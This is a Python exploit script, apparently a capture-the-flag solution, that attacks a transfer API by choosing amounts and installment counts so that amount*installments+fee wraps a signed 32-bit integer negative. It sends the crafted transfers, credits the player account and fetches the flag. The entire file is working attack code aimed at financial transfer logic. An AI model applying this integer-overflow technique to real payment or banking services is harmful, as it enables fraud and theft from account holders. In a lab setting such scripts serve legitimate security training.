#!/usr/bin/env python3
"""Aegis integer-boundary: int32 wrap of amount*installments+fee in /api/transfer."""
import json, re, sys, time, urllib.request, http.cookiejar

H = "https://intbound.ctf.schlisa.org"
op = urllib.request.build_opener(urllib.request.HTTPCookieProcessor(http.cookiejar.CookieJar()))

def call(path, body=None):
    time.sleep(1.2)
    req = urllib.request.Request(H + path, data=None if body is None else json.dumps(body).encode(),
                                 headers={"content-type": "application/json"})
    try:
        return json.load(op.open(req))
    except urllib.error.HTTPError as e:
        return json.load(e)

S = call("/api/accounts")
bal = {a["id"]: a["balance"] for a in S["accounts"]}
fee, lo, hi = S["fee_cents"], S["target_balance"], S["target_max"]
W = 1 << 32

# treasury: max amount, n chosen so total in [2^31, 2^32) -> signed int32 wraps negative -> player gains
a2 = S["max_transfer_cents"]
# aim for ~half of the needed gain on treasury
n2 = (W - (lo - bal['player']) // 2 - fee) // a2
g2 = W - (a2 * n2 + fee)
# partner: amount limited so partner balance <= merchant_cap; find n so final lands in target window
a1 = min(700000, S["merchant_cap"] - bal["partner"])
for n1 in range(1, S["max_installments"] + 1):
    t1 = a1 * n1 + fee
    if 2**31 <= t1 < W and lo <= bal["player"] + g2 + (W - t1) <= hi:
        break
else:
    sys.exit("no parameters")
fmt = lambda c: f"{c // 100}.{c % 100:02d}"
print(call("/api/transfer", {"to": "treasury", "amount": fmt(a2), "installments": str(n2)})["message"])
print(call("/api/transfer", {"to": "partner", "amount": fmt(a1), "installments": str(n1)})["message"])
print(call("/api/flag"))
